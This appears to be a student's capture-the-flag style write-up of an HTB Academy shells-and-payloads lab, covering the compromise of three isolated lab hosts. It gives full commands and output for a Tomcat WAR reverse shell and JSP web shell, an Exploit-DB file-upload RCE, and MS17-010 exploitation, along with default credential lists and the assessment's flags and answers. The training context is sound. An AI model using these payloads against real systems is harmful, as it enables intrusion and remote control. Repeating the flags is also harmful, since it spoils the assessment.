# 🕵️ Shells & Payloads – The Live Engagement · My Write-up

```
 ____  _          _ _        ___     ____             _                 _
/ ___|| |__   ___| | |___   ( _ )   |  _ \ __ _ _   _| | ___   __ _  __| |___
\___ \| '_ \ / _ \ | / __|  / _ \/\ | |_) / _` | | | | |/ _ \ / _` |/ _` / __|
 ___) | | | |  __/ | \__ \ | (_>  < |  __/ (_| | |_| | | (_) | (_| | (_| \__ \
|____/|_| |_|\___|_|_|___/  \___/\/ |_|   \__,_|\__, |_|\___/ \__,_|\__,_|___/
                                                |___/
                 HTB Academy · Shells & Payloads · The Live Engagement
```

> 📖 My "read before the exam" notes: what I did, where I went wrong, and which attack vectors worked.

**Legend:** 🟢 worked · 🔴 failed · 🟡 my mistake · 🐇 rabbit hole · 💡 lesson

---

## 📋 Contents

1. Engagement at a Glance
2. Phase 0 – Getting Set Up
    - Step 1 – RDP into the foothold
    - Step 2 – Host discovery
3. Phase 1 – Host-1 (Windows · Tomcat)
    - Step 3 – Recon
    - Step 4 – Dead ends on port 80
    - Step 5 – Tomcat Manager → WAR payload → shell
4. Phase 2 – Host-2 (Linux · Web App)
    - Step 6 – Getting the exploit into Metasploit
    - Step 7 – Running it (and the VHOST problem)
    - Step 8 – On the box
5. Phase 3 – Host-3 (Windows · SMB)
    - Step 9 – Recon
    - Step 10 – MS17-010 → SYSTEM
6. Answers
7. Exam Prep: Things to Know Cold
8. Attack Vectors to Remember
9. Key Takeaways

---

## 🎯 Engagement at a Glance

|||
|---|---|
|**Access**|RDP into a Parrot foothold (`htb-student`) → internal network `172.16.0.0/23`|
|**Goal**|Get a shell on a Windows host, a Linux host and a web app, and identify the shell environment|
|**Rule #1**|Targets can **only** reach the foothold → every listener and LHOST = **`172.16.1.5`**|

|Host|IP|OS|Name|Way in|
|---|---|---|---|---|
|Host-1|`172.16.1.11`|Windows Server 2019|`SHELLS-WINSVR`|Tomcat Manager → WAR upload → reverse shell|
|Host-2|`172.16.1.12`|Ubuntu 20.04|`blog.inlanefreight.local` / `shells-nixsvr`|Blog file-upload RCE (EDB 50064) → PHP bind shell|
|Host-3|`172.16.1.13`|Windows Server 2016|`SHELLS-WINBLUE`|MS17-010 (`ms17_010_psexec`) → SYSTEM|

```
  Pwnbox ──RDP──► FOOTHOLD 172.16.1.5 (Parrot)  ◄── all listeners live here
                       │
        ┌──────────────┼───────────────────────────┐
        ▼              ▼                            ▼
   Host-1 .11      Host-2 .12                  Host-3 .13
   Tomcat :8080    blog (PHP) :80              SMB :445
   WAR → nc 4444   upload RCE → bind 4444      MS17-010 → meterpreter 4444
   🏁 C:\Shares\   🏁 /customscripts           🏁 Administrator\Desktop
```

---

## 🧰 Phase 0 – Getting Set Up

### Step 1 – RDP into the foothold

#### What I ran

```bash
xfreerdp /v:<foothold IP> /u:htb-student /p:'HTB_@cademy_stdnt!'
```

#### 💡 Lesson

Quote the password. Characters like `!` and `@` can be eaten by the shell.

### Step 2 – Host discovery

#### What I ran

```bash
sudo nmap -sn 172.16.1.0/23 -oA hosts
```

#### What I found

|IP|Name|
|---|---|
|`172.16.1.11`|`status.inlanefreight.local`|
|`172.16.1.12`|`blog.inlanefreight.local`|
|`172.16.1.13`|(no name)|
|`172.16.1.5`|no MAC shown → **this is the foothold itself**|

#### 💡 Lessons

- `-sn` = ping sweep only (no port scan). On a local subnet with sudo, nmap uses ARP, which is fast and reliable.
- The host with no MAC address in the output is the machine you're scanning from.

---

## 🪟 Phase 1 – Host-1 (Windows · Tomcat)

### Step 3 – Recon

#### What I ran

```bash
nmap -p- 172.16.1.11                 # all TCP ports (~4 min)
sudo nmap -A 172.16.1.11             # versions + scripts + OS
```

#### 🟡 Mistake

`nmap -O` without sudo → `TCP/IP fingerprinting requires root privileges`. OS detection (and `-A`) needs **sudo**.

#### What I found

|Port|Service|
|---|---|
|80|IIS 10.0 – "Inlanefreight Server Status" (ASP.NET 4.0.30319)|
|135/139/445|RPC / SMB – **Windows Server 2019 Standard 17763**|
|515|Microsoft LPD (printer)|
|1801, 2103/2105/2107|MSMQ|
|3389|RDP – cert CN `shells-winsvr`|
|5985 / 47001|WinRM|
|**8080**|**Apache Tomcat 10.0.11**|

Hostname from the RDP NTLM info and SMB discovery: **`SHELLS-WINSVR`**.

### Step 4 – Dead ends on port 80 🐇

#### What I ran

```bash
nikto -h http://172.16.1.11
gobuster dir -u http://172.16.1.11 -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt \
  -x php,html,txt,bak,zip,conf,log,sql,env,old -t 50 -o gob_root.txt
```

#### 🟡 Mistakes

- My multi-line gobuster command had **blank lines between the `\` continuations**, so bash ran `-w`, `-x`, `-t` as separate commands.
- **SecLists isn't installed on the foothold.** The wordlists there are in `/usr/share/dirb/` and `/usr/share/dirbuster/wordlists/`.

#### Result

🔴 A static brochure site (index, about, services, gallery, contact). The uppercase duplicates (`/Index.html`, `/IMAGES`) are just IIS being case-insensitive, and the 400 errors on `/*` and `/http%3A…` are noise.

#### 💡 Lesson

I spent time on port 80 while **Tomcat on 8080** was sitting there. A Tomcat (or Jenkins, or any admin console) on a box is usually the intended way in, so look at it first.

### Step 5 – Tomcat Manager → WAR payload → shell

#### Finding the creds

The Tomcat **Manager App** (`http://172.16.1.11:8080/manager/html`) asks for a login. The credentials were on the **foothold's desktop**:

```
tomcat : Tomcatadm
```

💡 In an engagement, check the machine you're already on (desktop, home folder, notes, browser history) before attacking anything.

#### Building the payload

Tomcat runs Java, so the payload is a **WAR file** (a zip of a Java web app). Option A is a reverse shell from msfvenom:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=172.16.1.5 LPORT=4444 -f war -o shell.war
```

Option B is a JSP **web shell** packed into a WAR by hand, for when the reverse shell won't fire:

```bash
# shell.jsp = small JSP that runs request.getParameter("cmd") via Runtime.getRuntime().exec("cmd.exe /c " + cmd)
jar -cvf shell.war shell.jsp
# → browse to http://172.16.1.11:8080/shell/shell.jsp?cmd=whoami
```

🟡 It took me a few builds (`shell.war`, `shell2.war`, `shell3.war` are still in my home folder) to get one that worked.

#### Catching the shell

🟡 My first question was whether the listener goes on my Pwnbox or the foothold. It has to be **the foothold**: Host-1 can't route to the Pwnbox.

```bash
# on the FOOTHOLD
nc -lvnp 4444
```

Then: Manager App → **WAR file to deploy** → upload `shell.war` → click the new `/shell` path in the app list → 🟢 the shell connects back.

```cmd
dir C:\Shares\
```

🏁 Folder: **`dev-share`**

#### 💡 Lessons

- Deploying a WAR = running your code as the Tomcat service account. Manager access is effectively RCE.
- The URL of a deployed WAR = the **file name** without `.war` (`shell.war` → `/shell/`).
- **HTTP 500 on deploy/visit?** Rebuild the payload, try the JSP web shell route, or check that the WAR's internal path is right.

---

## 🐧 Phase 2 – Host-2 (Linux · Web App)

### Step 6 – Getting the exploit into Metasploit

The hint pointed to **Exploit-DB 50064**: _Lightweight facebook-styled blog 1.3 – Remote Code Execution (Authenticated) (Metasploit)_.

#### What I ran

```bash
searchsploit 50064                         # → php/webapps/50064.rb
# msfconsole: search edb:50064 → No results (not bundled in this MSF version)
searchsploit -m 50064                      # copy it out
mkdir -p ~/.msf4/modules/exploits/custom
mv 50064.rb ~/.msf4/modules/exploits/custom/
```

```
msf6 > reload_all
msf6 > use exploit/custom/50064
```

#### 🟡 Mistakes

- `cd /moduels/...` (typo) and `cd /modules/...`: the custom module folder is under **`~/.msf4/`**, not `/`.
- `reload_all` showed warnings about three `.go` modules. Those are unrelated and harmless.

#### What the module does (from reading the `.rb`)

1. GETs `/`, grabs the CSRF token and a cookie
2. Logs in via `ajax.php` (`action=login`)
3. Uploads a **PHP** payload named `mia.php`, disguised with a PNG header (`image/png`), via `ajax.php?action=upload_image`
4. Requests the uploaded file to trigger it

- Default payload: **`php/meterpreter/bind_tcp`**
- Options: `USERNAME`, `PASSWORD`, `TARGETURI` + `RHOSTS`, `RPORT`, `VHOST`

### Step 7 – Running it (and the VHOST problem)

#### Creds

The exploit is authenticated. The login was findable **on foothold machine in a doc**:

```
admin : admin123!@#
```

#### What I ran

```
set USERNAME admin
set PASSWORD admin123!@#
set RHOSTS 172.16.1.12
run
```

#### 🔴 Error

```
Exploit failed: NoMethodError undefined method `split' for nil:NilClass
```

Setting `RHOSTS` to the hostname didn't help either.

#### 🟢 Fix

```
set VHOST blog.inlanefreight.local
run
```

```
[*] Got CSRF token: 40fc8fe1f0
[+] Successfully logged in with admin
[+] Shell uploaded as data/i/4l5S.php
[*] Started bind TCP handler against 172.16.1.12:4444
[*] Meterpreter session 1 opened
```

#### 💡 Why VHOST mattered

`RHOSTS` = where to connect. `VHOST` = the `Host:` header = **which site** the server returns. Without it, the server sent its default page, the blog's CSRF token wasn't there, and the module's `.split()` crashed on nothing.

> [!IMPORTANT] **Website served by name? → `set VHOST <hostname>`.** `NoMethodError … for nil:NilClass` / "token not found" = the exploit got the wrong page.

#### 💡 Bind vs reverse

The default payload was a **bind** shell: the target listens on 4444 and Metasploit connects **to** it, so no LHOST was needed. That's why the session line shows `0.0.0.0:0 -> 172.16.1.12:4444`.

### Step 8 – On the box

```
meterpreter > id          # 🟡 Unknown command: Meterpreter ≠ a shell
meterpreter > shell       # drop into a real OS shell
id                        # uid=33(www-data)
hostname                  # shells-nixsvr
cat /etc/os-release       # Ubuntu 20.04.3 LTS (Focal Fossa)
cat /customscripts/flag.txt
```

🏁 Distro: **`ubuntu`** · Shell language: **`php`** · Flag: **`B1nD_Shells_r_cool`**

---

## 🪟 Phase 3 – Host-3 (Windows · SMB)

### Step 9 – Recon

#### What I ran

```bash
nmap -p- 172.16.1.13
nmap -sC -sV -p80,135,445,5985,47001,49664-49670 172.16.1.13
```

🟡 My first `-sC -sV` run had **no target IP** → `No targets were specified`.

#### What I found

|Port|Service|
|---|---|
|80|IIS 10.0 (directory listing title `172.16.1.13 - /`)|
|135/139/445|SMB – **Windows Server 2016 Standard 14393**|
|5985 / 47001|WinRM|

Hostname: **`SHELLS-WINBLUE`**. The name practically says "EternalBlue".

### Step 10 – MS17-010 → SYSTEM

#### 🐇 BlueKeep detour

`search blue` showed BlueKeep, so I ran its scanner. Nothing happened because **3389 isn't open** on this host. BlueKeep is an **RDP** bug, so the open ports should have ruled it out.

#### What worked

```
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 > setg RHOSTS 172.16.1.13
msf6 > run
[+] Host is likely VULNERABLE to MS17-010! - Windows Server 2016 Standard 14393 x64

msf6 > use exploit/windows/smb/ms17_010_psexec
msf6 > set LHOST 172.16.1.5
msf6 > run
[+] Overwrite complete... SYSTEM session obtained!
[*] Meterpreter session 1 opened (172.16.1.5:4444 -> 172.16.1.13:49671)
```

🟡 `use3` → `Unknown command`: it needs a space (`use 3`).

#### On the box

```
meterpreter > shell
C:\Windows\system32> type C:\Users\Administrator\Desktop\Skills-flag.txt
```

🟡 `cat` and `typ` don't exist in cmd. It's **`type`**.

🏁 Flag: **`One-H0st-Down!`**

#### 💡 Why `ms17_010_psexec` and not `ms17_010_eternalblue`

|Module|How|Best for|
|---|---|---|
|`ms17_010_eternalblue`|Kernel pool corruption|Win 7 / 2008 R2. Can **blue-screen** the target|
|`ms17_010_psexec`|Named-pipe write-what-where → becomes SYSTEM → runs payload like psexec|Newer Windows (2012/2016), **more stable**|

Always run the scanner (`smb_ms17_010`) first, which also tells you the exact OS and architecture.

---

## 🎓 Exam Prep: Things to Know Cold

### Which shell am I in? (Objective 4)

|Check|cmd.exe|PowerShell|Linux|
|---|---|---|---|
|Prompt|`C:\>`|`PS C:\>`|`$` / `#`|
|Command|`echo %COMSPEC%`|`$PSVersionTable`|`echo $SHELL` · `ps -p $$`|
|Who am I|`whoami`|`whoami`|`id` · `whoami`|
|Read a file|`type file`|`Get-Content file` / `cat`|`cat file`|

Meterpreter is **neither**: it has its own commands (`getuid`, `sysinfo`, `ls`, `cat`, `download`). Use `shell` to drop into the OS shell, and `exit` to get back.

### Bind vs reverse

||Reverse|Bind|
|---|---|---|
|Who listens|**You** (`nc -lvnp`)|**The target**|
|Who connects|Target → you|You → target|
|Needs|LHOST reachable from target|Target port reachable from you|
|Firewall|Usually works (outbound allowed)|Often blocked (inbound)|

### Tomcat Manager checklist

- Paths: `/manager/html` (GUI) · `/manager/text` (scriptable) · `/host-manager/html`
- Common default creds: `tomcat:tomcat`, `admin:admin`, `tomcat:s3cret`, `admin:` (empty), `both:tomcat`, `role1:role1`. Metasploit can try a list: `auxiliary/scanner/http/tomcat_mgr_login`. Also check `tomcat-users.xml` if you can read files.
- Payload: `msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ip> LPORT=<port> -f war -o shell.war`
- Or Metasploit: `exploit/multi/http/tomcat_mgr_upload` (needs the Manager creds)
- Deploy → browse to `/<warname>/` → shell

### Upgrade a dumb Linux shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'   # or python / script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

### Metasploit quick wins

|Need|Command|
|---|---|
|Module not bundled|`searchsploit -m <id>` → `~/.msf4/modules/exploits/custom/` → `reload_all`|
|Same target for every module|`setg RHOSTS <ip>`|
|Website by name|`set VHOST <name>`|
|Shell from Meterpreter|`shell`|
|Background a session|`background` / Ctrl+Z · `sessions -i <n>`|

---

## 🧠 Attack Vectors to Remember

|#|Vector|Host|Key command|
|---|---|---|---|
|1|Creds on the box you already own|Host-1|Look at the foothold desktop / home folder|
|2|Tomcat Manager WAR deploy|Host-1|`msfvenom -p java/jsp_shell_reverse_tcp ... -f war`|
|3|Creds published on the web app|Host-2|Read the site's own pages/posts|
|4|Authenticated file-upload RCE (EDB 50064)|Host-2|`use exploit/custom/50064` + `VHOST`|
|5|MS17-010 (EternalRomance/psexec)|Host-3|`auxiliary/scanner/smb/smb_ms17_010` → `exploit/windows/smb/ms17_010_psexec`|

## ✅ Key Takeaways

- 💡 **Pivot setups: LHOST = the machine the target can reach.** Here that's the foothold (`172.16.1.5`), not the Pwnbox.
- 💡 **Admin consoles first** (Tomcat 8080) before static websites on 80.
- 💡 **Check the box you're on** for creds before attacking anything else.
- 💡 **`set VHOST`** whenever a site is served by name. `nil:NilClass` errors = wrong page.
- 💡 **Match the exploit to the open port:** BlueKeep = 3389, MS17-010 = 445.
- 💡 **Scanner before exploit:** `smb_ms17_010` confirms the bug and the OS.
- 💡 **Meterpreter ≠ shell:** `shell` for OS commands. Windows reads files with `type`, not `cat`.
- 💡 The foothold has no SecLists. Know where `dirb`/`dirbuster` wordlists live.

```
   ___________
  |  GG  WP   |
  |___________|
   (\__/) ||
   (•ㅅ•) ||
   / 　 づ
```